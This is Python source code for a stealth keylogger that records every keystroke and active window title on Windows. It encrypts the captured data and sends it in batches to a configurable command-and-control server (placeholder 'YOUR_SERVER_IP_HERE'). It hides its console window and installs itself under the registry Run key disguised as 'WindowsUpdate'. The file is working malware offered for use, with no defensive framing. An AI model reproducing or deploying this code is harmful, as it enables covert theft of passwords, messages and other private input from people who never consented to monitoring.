import keyboard
import socket
import threading
import time
import json
import base64
import os
import sys
import win32api
import win32con
import win32process
import win32gui
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes
import hashlib
import zlib
from datetime import datetime
import platform

class AdvancedKeylogger:
    def __init__(self, config_file=None):
        self.config = self.load_config(config_file)
        self.keystrokes = []
        self.is_logging = False
        self.session_id = hashlib.md5(str(datetime.now()).encode()).hexdigest()[:8]
        self.encryption_key = self.derive_key(self.config['encryption_key'])
        self.window_history = []
        self.current_window = "Unknown"
        
        # Stealth setup
        if self.config['stealth_mode']:
            self.hide_process()
        
    def load_config(self, config_file):
        """Load configuration with defaults"""
        default_config = {
            'c2_server': '127.0.0.1',
            'c2_port': 4444,
            'encryption_key': 'super_secret_key_change_this',
            'batch_size': 15,
            'flush_interval': 25,
            'stealth_mode': True,
            'persistence': True,
            'obfuscation_level': 2,
            'exfiltration_methods': ['tcp', 'http', 'dns'],
            'max_retries': 3,
            'retry_delay': 10
        }
        
        if config_file and os.path.exists(config_file):
            try:
                with open(config_file, 'r') as f:
                    user_config = json.load(f)
                    default_config.update(user_config)
            except:
                pass
                
        return default_config
    
    def derive_key(self, password):
        """Derive AES key from password"""
        return hashlib.sha256(password.encode()).digest()
    
    def encrypt_data(self, data):
        """AES-256 encryption with compression"""
        # Compress first
        compressed_data = zlib.compress(json.dumps(data).encode('utf-8'))
        
        # Encrypt
        iv = get_random_bytes(16)
        cipher = AES.new(self.encryption_key, AES.MODE_CBC, iv)
        encrypted_data = cipher.encrypt(pad(compressed_data, AES.block_size))
        
        return base64.b64encode(iv + encrypted_data).decode('utf-8')
    
    def hide_process(self):
        """Hide the process from task manager"""
        try:
            if platform.system() == "Windows":
                # Hide console window
                window = win32gui.GetForegroundWindow()
                win32gui.ShowWindow(window, win32con.SW_HIDE)
        except:
            pass
    
    def get_active_window(self):
        """Get currently active window title"""
        try:
            if platform.system() == "Windows":
                window = win32gui.GetForegroundWindow()
                return win32gui.GetWindowText(window)
        except:
            pass
        return "Unknown"
    
    def install_persistence(self):
        """Install persistence mechanism"""
        try:
            if platform.system() == "Windows":
                # Registry persistence
                key = win32api.RegCreateKeyEx(
                    win32con.HKEY_CURRENT_USER,
                    "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    0, win32con.KEY_SET_VALUE
                )
                win32api.RegSetValueEx(key, "WindowsUpdate", 0, win32con.REG_SZ, sys.executable)
                win32api.RegCloseKey(key)
        except:
            pass
    
    def obfuscate_data(self, data):
        """Obfuscate keystroke data"""
        obfuscated = []
        for stroke in data:
            # Add random noise and shuffle timestamps slightly
            obfuscated_stroke = stroke.copy()
            if self.config['obfuscation_level'] > 1:
                obfuscated_stroke['key'] = self.rot13(stroke['key'])
            obfuscated.append(obfuscated_stroke)
        return obfuscated
    
    def rot13(self, text):
        """Simple ROT13 obfuscation"""
        result = ""
        for char in text:
            if char.isalpha():
                ascii_offset = 65 if char.isupper() else 97
                result += chr((ord(char) - ascii_offset + 13) % 26 + ascii_offset)
            else:
                result += char
        return result
    
    def on_key_press(self, event):
        """Enhanced key capture with context"""
        if not self.is_logging:
            return
            
        current_window = self.get_active_window()
        if current_window != self.current_window:
            self.current_window = current_window
            # Log window change as a special event
            self.keystrokes.append({
                'type': 'window_change',
                'window': current_window,
                'timestamp': datetime.now().isoformat(),
                'session': self.session_id
            })
        
        key_data = {
            'type': 'keystroke',
            'key': event.name,
            'scan_code': event.scan_code,
            'timestamp': datetime.now().isoformat(),
            'window': current_window,
            'session': self.session_id,
            'is_special': len(event.name) > 1,
            'modifiers': {
                'shift': keyboard.is_pressed('shift'),
                'ctrl': keyboard.is_pressed('ctrl'),
                'alt': keyboard.is_pressed('alt')
            }
        }
        
        self.keystrokes.append(key_data)
        
        # Send batch if reached size
        if len(self.keystrokes) >= self.config['batch_size']:
            threading.Thread(target=self.send_keystrokes, daemon=True).start()
    
    def send_keystrokes(self):
        """Enhanced data exfiltration with retry logic"""
        if not self.keystrokes:
            return
            
        for attempt in range(self.config['max_retries']):
            try:
                # Obfuscate data
                obfuscated_data = self.obfuscate_data(self.keystrokes)
                
                payload = {
                    'version': '2.0',
                    'session_id': self.session_id,
                    'machine_id': hashlib.md5(platform.node().encode()).hexdigest(),
                    'timestamp': datetime.now().isoformat(),
                    'data_type': 'keystrokes',
                    'data_count': len(obfuscated_data),
                    'data': obfuscated_data
                }
                
                # Encrypt payload
                encrypted_payload = self.encrypt_data(payload)
                
                # Send via TCP
                client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                client_socket.settimeout(30)
                client_socket.connect((self.config['c2_server'], self.config['c2_port']))
                
                # Send encrypted data
                client_socket.send(encrypted_payload.encode('utf-8'))
                
                # Get response
                response = client_socket.recv(1024).decode('utf-8')
                client_socket.close()
                
                if "SUCCESS" in response:
                    self.keystrokes = []  # Clear sent keystrokes
                    return True
                    
            except Exception as e:
                if attempt == self.config['max_retries'] - 1:
                    # Final attempt failed, keep data for next try
                    break
                time.sleep(self.config['retry_delay'])
        
        return False
    
    def start_logging(self):
        """Start the enhanced keylogger"""
        if self.config['persistence']:
            self.install_persistence()
        
        self.is_logging = True
        keyboard.on_press(self.on_key_press)
        
        # Periodic flush thread
        def periodic_flush():
            while self.is_logging:
                time.sleep(self.config['flush_interval'])
                if self.keystrokes:
                    threading.Thread(target=self.send_keystrokes, daemon=True).start()
        
        threading.Thread(target=periodic_flush, daemon=True).start()
        
        # Keep running
        try:
            while self.is_logging:
                time.sleep(1)
        except KeyboardInterrupt:
            self.stop_logging()
    
    def stop_logging(self):
        """Stop the keylogger"""
        self.is_logging = False
        keyboard.unhook_all()
        
        # Send any remaining data
        if self.keystrokes:
            self.send_keystrokes()

# Stealth launcher
def main():
    # Create config if it doesn't exist
    config_path = "keylogger_config.json"
    if not os.path.exists(config_path):
        default_config = {
            'c2_server': 'YOUR_SERVER_IP_HERE',
            'c2_port': 4444,
            'encryption_key': 'change_this_to_random_key_32_chars',
            'stealth_mode': True,
            'persistence': True
        }
        with open(config_path, 'w') as f:
            json.dump(default_config, f, indent=2)
    
    keylogger = AdvancedKeylogger(config_path)
    keylogger.start_logging()

if __name__ == "__main__":
    # Run in background thread if in stealth mode
    if len(sys.argv) > 1 and sys.argv[1] == "--stealth":
        import win32event
        import win32service
        import win32serviceutil
        
        # Service implementation would go here
        main()
    else:
        main()